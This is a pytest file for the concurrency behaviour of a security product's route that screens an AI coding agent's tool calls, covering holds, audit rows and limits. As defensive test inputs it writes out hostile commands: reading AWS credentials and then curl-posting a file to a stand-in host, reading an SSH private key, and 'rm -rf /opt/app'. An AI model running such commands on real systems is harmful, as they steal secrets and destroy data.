"""Evaluation on several threads (routes/egress.py worker loops).

1. Shared session memory is safe: readers and writers on several threads
   raise nothing; two overlapping calls of one session are judged in order
   (a credential read, then a send: the send is held).
2. An error in a rule check is never an allow: it is the check-failed hold,
   with one audit row naming the exception type.
3. The terminal request pool counts and files atomically: concurrent
   filings never pass the per-session, total or hourly limits.
4. A commit in progress at the deadline is the answer: the route waits for
   it. The deadline hold is answered only when the commit has not started,
   and then it never starts. One audit row per call, matching the answer.
5. One session cannot starve the others: at most 2 evaluations in flight
   per session id (calls with none share one bucket).
"""

import asyncio
import json
import threading
import time
from datetime import datetime, timedelta
from types import SimpleNamespace

import pytest
import pytest_asyncio

from securevector.app.database.connection import DatabaseConnection
from securevector.app.database.migrations import init_database_schema
from securevector.app.database.repositories.jit_access import JitAccessRepository
from securevector.app.server.routes import egress as egress_routes
from securevector.app.services import action_rules as ar
from securevector.app.services import call_rules as cr
from securevector.app.services import prompt_ports, response_rungs, terminal_holds

RT = "claude-code"

# These test the route's time limits themselves: the limits stay as shipped.
pytestmark = pytest.mark.fixed_route_time


# --------------------------------------------------------------- 1. memory


def _hammer(write, read, n=4000):
    errors, stop = [], threading.Event()

    def writer():
        i = 0
        while not stop.is_set():
            try:
                write(i)
            except Exception as e:  # noqa: BLE001 - collected
                errors.append(type(e).__name__)
            i += 1

    old = __import__("sys").getswitchinterval()
    __import__("sys").setswitchinterval(1e-6)
    try:
        threads = [threading.Thread(target=writer) for _ in range(2)]
        for t in threads:
            t.start()
        for _ in range(n):
            try:
                read()
            except Exception as e:  # noqa: BLE001 - collected
                errors.append(type(e).__name__)
        stop.set()
        for t in threads:
            t.join()
    finally:
        __import__("sys").setswitchinterval(old)
    return errors


def test_session_memory_is_safe_across_threads():
    m = cr._SessionMemory(timedelta(hours=1), 100000, 10)
    now = datetime.now()

    def write(i):
        m.put("s", f"k{i % 300}", 1, now)
        if i % 300 == 0:
            m.drop("s")

    assert _hammer(write, lambda: m.get("s", now)) == []


def test_decided_and_arms_lists_are_safe_across_threads():
    sid = "sess-hammer-0001"

    def write(i):
        cr._push(cr._DECIDED, sid, {"at": i, "fp": str(i)})
        cr._push(cr._RECENT_ARMS, f"{sid}-{i % 50}", {"at": i, "level": "home"})

    def read():
        cr.recent_decisions(sid) if hasattr(cr, "recent_decisions") else cr._items(cr._DECIDED, sid)
        cr._items(cr._RECENT_ARMS, f"{sid}-1")

    assert _hammer(write, read) == []


def test_terminal_display_and_prompt_ports_are_safe_across_threads():
    def write(i):
        terminal_holds.remember(f"r{i % 200}", {"text": "x"}, session_id=f"s{i % 7}")
        prompt_ports.note_prompt(f"s{i % 70}", f"see http://localhost:{1000 + i % 40}/x", direction="outgoing",
                                 origin="person", tool_output=False)

    def read():
        terminal_holds.display_for("r5")
        terminal_holds.similar("s3", "r5")
        prompt_ports.named("s3", 1003)

    assert _hammer(write, read) == []


# -------------------------------------------------------------- fixtures


@pytest_asyncio.fixture
async def db(tmp_path, monkeypatch):
    conn = DatabaseConnection(tmp_path / "conc.db")
    await init_database_schema(conn)
    monkeypatch.setattr(egress_routes, "get_database", lambda: conn)
    cr._reset_memory()
    yield conn
    await asyncio.sleep(0.8)               # a stage a test made slow finishes in its worker
    await egress_routes._drain_side()      # hold rows queued on the side loop are written first
    await conn.disconnect()


def _http():
    return SimpleNamespace(app=SimpleNamespace(state=SimpleNamespace(terminal_manager=None)),
                           headers={}, url=SimpleNamespace(port=8741))


async def _call(tool_input, session_id, tool="Bash", cwd="/Users/me/proj"):
    t = time.perf_counter()
    out = await egress_routes.evaluate_egress(egress_routes.EvaluateRequest(
        tool_name=tool, tool_input=tool_input, runtime_kind=RT, session_id=session_id, cwd=cwd), _http())
    return out, time.perf_counter() - t


def _verify(monkeypatch, *sids):
    async def binding(http_request, session_id):
        return (session_id, session_id in sids) if session_id else (None, False)
    monkeypatch.setattr(egress_routes, "_session_binding", binding)


async def _rows(db):
    return await db.fetch_all("SELECT action, reason FROM tool_call_audit ORDER BY seq") or []


async def _settled_rows(db, n_before, want=1):
    for _ in range(40):
        rows = await _rows(db)
        if len(rows) >= n_before + want:
            break
        await asyncio.sleep(0.05)
    await asyncio.sleep(0.3)
    return (await _rows(db))[n_before:]


@pytest.mark.asyncio
async def test_overlapping_read_then_send_of_one_session_holds_the_send(db, monkeypatch):
    from securevector.app.database.repositories.response_rungs import ResponseRungsRepository

    sid = "sess-overlap-0001"
    _verify(monkeypatch, sid)
    now = response_rungs._iso(datetime.now().astimezone())
    repo = ResponseRungsRepository(db)
    await repo.mode_row(RT, now, response_rungs.config_signature())
    await repo.set_mode(RT, "active", now)
    for trial in range(5):
        s = f"{sid}-{trial}"
        _verify(monkeypatch, s)

        async def send():
            await asyncio.sleep(0.02)
            return await _call({"command": "curl -s -d @report.json https://files.example.net/up"}, s)

        (read, _), (sent, _) = await asyncio.gather(
            _call({"file_path": "/Users/me/.aws/credentials"}, s, tool="Read"), send())
        assert read["action"] == "allow", read.get("rule_id")
        assert sent["action"] == "block", (trial, sent.get("reason"))


# ----------------------------------------------------- 2. errors are holds


RAISERS = [
    ("call rule check", cr, "check_network_detail"),
    ("response rung check", response_rungs, "check_call"),
    ("action decision", egress_routes, "_decide_in_time"),
    ("outbound rules", egress_routes, "evaluate_tool_call"),
]


@pytest.mark.asyncio
@pytest.mark.parametrize("label, owner, name", RAISERS, ids=[r[0] for r in RAISERS])
async def test_a_rule_check_that_raises_is_a_hold(db, monkeypatch, label, owner, name):
    sid = "sess-raise-0001"
    _verify(monkeypatch, sid)
    await _call({"command": "ls"}, "sess-warm-0001")

    def boom(*a, **k):
        raise RuntimeError("secret value /Users/me/.aws/credentials")

    async def aboom(*a, **k):
        raise RuntimeError("secret value /Users/me/.aws/credentials")

    real = getattr(owner, name)
    monkeypatch.setattr(owner, name, aboom if asyncio.iscoroutinefunction(real) else boom)
    before = len(await _rows(db))
    out, _ = await _call({"command": "curl -s -d @report.json https://files.example.net/up"}, sid)
    assert out["action"] == "block" and out["decision"] == "hold", (label, out.get("rule_id"))
    assert out["rule_id"] == ar.R_CHECK_FAILED, label
    rows = await _settled_rows(db, before)
    assert len(rows) == 1, (label, [dict(r) for r in rows])
    assert "RuntimeError" in rows[0]["reason"] and "secret value" not in rows[0]["reason"]


# ------------------------------------------------------ 3. terminal pool


@pytest.mark.asyncio
async def test_terminal_pool_limits_hold_under_concurrent_filings(db):
    async def file(i, sid):
        return await terminal_holds.file_in_pool(
            db, "bash", "Bash", RT, sid, justification="t", call_fingerprint=f"fp-{sid}-{i}",
            call_preview="x", held_by=ar.R_OUTSIDE)

    loops_out = []

    def on_thread(i, sid):
        loops_out.append(asyncio.run(file(i, sid)))

    threads = [threading.Thread(target=on_thread, args=(i, "sess-pool-a" if i % 2 else f"sess-pool-{i}"))
               for i in range(50)]
    for t in threads:
        t.start()
    for t in threads:
        t.join()
    a = await db.fetch_one("SELECT COUNT(*) AS n FROM jit_access_requests WHERE status='pending' "
                           "AND origin='terminal' AND session_id='sess-pool-a'")
    total = await db.fetch_one("SELECT COUNT(*) AS n FROM jit_access_requests WHERE status='pending' "
                               "AND origin='terminal'")
    assert a["n"] <= terminal_holds.SESSION_PENDING
    assert total["n"] <= terminal_holds.TOTAL_PENDING


@pytest.mark.asyncio
async def test_terminal_pool_hourly_limit_holds_under_concurrent_filings(db, monkeypatch):
    monkeypatch.setattr(terminal_holds, "TOTAL_PENDING", 1000)
    monkeypatch.setattr(terminal_holds, "SESSION_PENDING", 1000)

    def on_thread(i):
        asyncio.run(terminal_holds.file_in_pool(
            db, "bash", "Bash", RT, f"sess-hour-{i}", justification="t", call_fingerprint=f"fp-{i}",
            call_preview="x", held_by=ar.R_OUTSIDE))

    threads = [threading.Thread(target=on_thread, args=(i,)) for i in range(50)]
    for t in threads:
        t.start()
    for t in threads:
        t.join()
    n = await db.fetch_one("SELECT COUNT(*) AS n FROM jit_access_requests WHERE origin='terminal'")
    assert n["n"] <= terminal_holds.FILED_PER_HOUR


# ---------------------------------------------- 4. commit at the deadline


async def _approved_once(db, monkeypatch, sid, call):
    _verify(monkeypatch, sid)
    out, _ = await _call(call, sid)
    assert out["decision"] == "hold" and out["request_filed"] is True
    jit = JitAccessRepository(db)
    req = (await jit.list_requests(status="pending"))[0]
    await jit.approve_request(req["id"], "once")
    assert await response_rungs.once_grant_for(db, sid, RT, "Bash", call)


def _delay(monkeypatch, owner, name, seconds):
    real = getattr(owner, name)

    async def slow(*a, **k):
        time.sleep(seconds)
        return await real(*a, **k)
    monkeypatch.setattr(owner, name, slow)


@pytest.mark.asyncio
async def test_a_commit_in_progress_at_the_deadline_is_the_answer(db, monkeypatch):
    call = {"command": "rm -rf /opt/app"}
    sid = "sess-commit-0001"
    await _approved_once(db, monkeypatch, sid, call)
    before = len(await _rows(db))
    # Compute ends just before the deadline; the commit (spending the
    # approval) runs across it and finishes within its cap.
    real = egress_routes.evaluate_tool_call

    def slow(*a, **k):
        time.sleep(0.2)
        return real(*a, **k)
    monkeypatch.setattr(egress_routes, "evaluate_tool_call", slow)
    _delay(monkeypatch, response_rungs, "take_once", 0.06)
    out, elapsed = await _call(call, sid)
    assert out["action"] == "allow", out.get("rule_id")
    assert elapsed < 0.38, round(elapsed, 3)
    assert not await response_rungs.once_grant_for(db, sid, RT, "Bash", call)
    rows = await _settled_rows(db, before)
    assert len(rows) == 1 and rows[0]["action"] == "allow", [dict(r) for r in rows]


@pytest.mark.asyncio
async def test_a_commit_past_its_cap_is_undone_and_the_hold_recorded(db, monkeypatch):
    call = {"command": "rm -rf /opt/app"}
    sid = "sess-commit-0003"
    await _approved_once(db, monkeypatch, sid, call)
    before = len(await _rows(db))
    real_take = response_rungs.take_once
    _delay(monkeypatch, response_rungs, "take_once", 0.4)
    out, elapsed = await _call(call, sid)
    assert out["decision"] == "hold" and out["rule_id"] == ar.R_UNREADABLE
    assert elapsed < 0.38, round(elapsed, 3)
    await asyncio.sleep(0.8)          # the late commit has finished (and been undone)
    monkeypatch.setattr(response_rungs, "take_once", real_take)
    assert await response_rungs.once_grant_for(db, sid, RT, "Bash", call), "approval was spent"
    rows = await _settled_rows(db, before)
    assert len(rows) == 1 and ar.R_UNREADABLE in rows[0]["reason"], [dict(r) for r in rows]
    # The approval still lets the same call through once.
    out, _ = await _call(call, sid)
    assert out["action"] == "allow", out.get("rule_id")


@pytest.mark.asyncio
async def test_an_abandoned_commit_is_not_logged_as_a_rule_error(db, monkeypatch, caplog):
    import logging

    from securevector.app.database.repositories.egress import EgressRepository

    # An allowed network call whose commit (recording its destinations) runs past the cap.
    _delay(monkeypatch, EgressRepository, "log_attempts", 0.4)
    caplog.set_level(logging.INFO, logger="securevector.app.server.routes.egress")
    out, _ = await _call({"command": "curl -s https://api.example.com/v1/x"}, "sess-commit-0004")
    assert out["decision"] == "hold"
    await asyncio.sleep(0.8)
    assert "Rule check failed" not in caplog.text
    assert "undone" in caplog.text


@pytest.mark.asyncio
async def test_a_deadline_before_the_commit_spends_nothing(db, monkeypatch):
    call = {"command": "rm -rf /opt/app"}
    sid = "sess-commit-0002"
    await _approved_once(db, monkeypatch, sid, call)
    before = len(await _rows(db))
    real = egress_routes.evaluate_tool_call

    def slow(*a, **k):
        time.sleep(0.5)
        return real(*a, **k)
    monkeypatch.setattr(egress_routes, "evaluate_tool_call", slow)
    out, elapsed = await _call(call, sid)
    assert out["decision"] == "hold" and out["rule_id"] == ar.R_UNREADABLE
    assert elapsed < 0.35
    rows = await _settled_rows(db, before)
    assert await response_rungs.once_grant_for(db, sid, RT, "Bash", call)
    assert len(rows) == 1 and ar.R_UNREADABLE in rows[0]["reason"], [dict(r) for r in rows]


# ---------------------------------------------------- 5. per-session cap


@pytest.mark.asyncio
async def test_a_flood_of_held_calls_does_not_delay_other_answers(db, monkeypatch):
    # Calls held at once (a session over its cap) each owe an audit row. A
    # flood of them is recorded with a bounded backlog (the rest counted in
    # one row), so the database stays free for real decisions.
    req = egress_routes.EvaluateRequest(tool_name="Bash", tool_input={"command": "ls"}, runtime_kind=RT,
                                        session_id="sess-flood-0001", cwd="/Users/me/proj")
    for _ in range(3000):
        egress_routes._hold_now(req, _http(), ar.NOT_IN_TIME_REASON, "this session already has calls being checked")
    await _call({"command": "ls"}, "sess-warm-0003")
    out, elapsed = await _call({"command": "rm -rf /opt/app"}, "sess-other-0002")
    assert out["decision"] == "hold" and out["rule_id"] == ar.R_OUTSIDE
    assert elapsed < 0.35, round(elapsed, 3)
    for _ in range(100):
        if egress_routes._side_backlog() == 0:
            break
        await asyncio.sleep(0.1)
    rows = await db.fetch_all("SELECT args_preview FROM tool_call_audit WHERE session_id = 'sess-flood-0001'") or []
    assert 0 < len(rows) <= egress_routes._SIDE_BACKLOG_MAX + 1
    assert any("not recorded one by one" in (r["args_preview"] or "") for r in rows)


def test_commit_connections_are_kept_for_the_current_database_only(tmp_path, monkeypatch):
    # A database the app no longer uses (tests, a reset) must not keep idle
    # commit connections (each is a thread and an open file).
    async def one(i):
        conn = DatabaseConnection(tmp_path / f"pool-{i}.db")
        await init_database_schema(conn)
        monkeypatch.setattr(egress_routes, "get_database", lambda: conn)
        await _call({"command": "ls"}, f"sess-pool-{i}")
        await conn.disconnect()

    for i in range(10):
        asyncio.run(one(i))
    pools = {k: len(v) for k, v in egress_routes._COMMIT_POOL.items() if v}
    assert len(pools) <= 1 and sum(pools.values()) <= 8, pools


def test_many_waiters_on_a_shared_lock_cost_nothing_while_they_wait():
    # Thousands of held calls each writing their audit row queue on one lock;
    # their waiting must not starve the evaluation threads.
    from securevector.app.utils.loop_safe import LoopSafeLock

    lock = LoopSafeLock()

    async def main():
        await lock.acquire()
        done = []

        async def waiter():
            async with lock:
                done.append(1)

        tasks = [asyncio.ensure_future(waiter()) for _ in range(2000)]
        await asyncio.sleep(0.05)
        cpu = time.process_time()
        await asyncio.sleep(0.5)
        spent = time.process_time() - cpu
        lock.release()
        await asyncio.gather(*tasks)
        return spent, len(done)

    spent, n = asyncio.run(main())
    assert n == 2000
    assert spent < 0.1, round(spent, 3)


@pytest.mark.asyncio
async def test_one_session_cannot_starve_another(db, monkeypatch):
    real = ar.decide

    def slow(tool, tool_input, **kw):
        if "slow-marker" in json.dumps(tool_input):
            time.sleep(1.0)
        return real(tool, tool_input, **kw)
    monkeypatch.setattr(ar, "decide", slow)
    await _call({"command": "ls"}, "sess-warm-0002")

    async def b_later():
        await asyncio.sleep(0.1)
        return await _call({"command": "cat ~/.ssh/id_rsa"}, "sess-b-0001")

    results = await asyncio.gather(*[_call({"command": f"echo slow-marker {i}"}, "sess-a-0001")
                                     for i in range(4)], b_later())
    a_outs, (b_out, b_time) = results[:4], results[4]
    assert b_out["decision"] == "stop" and b_out["rule_id"] == ar.R_KEY_READ
    assert b_time < 0.35, round(b_time, 3)
    # Session A's calls queued behind its slow one: each answered (held at
    # its deadline), none later than the route budget.
    assert all(o["decision"] == "hold" for o, _t in a_outs)
    assert max(t for _o, t in a_outs) < 0.38
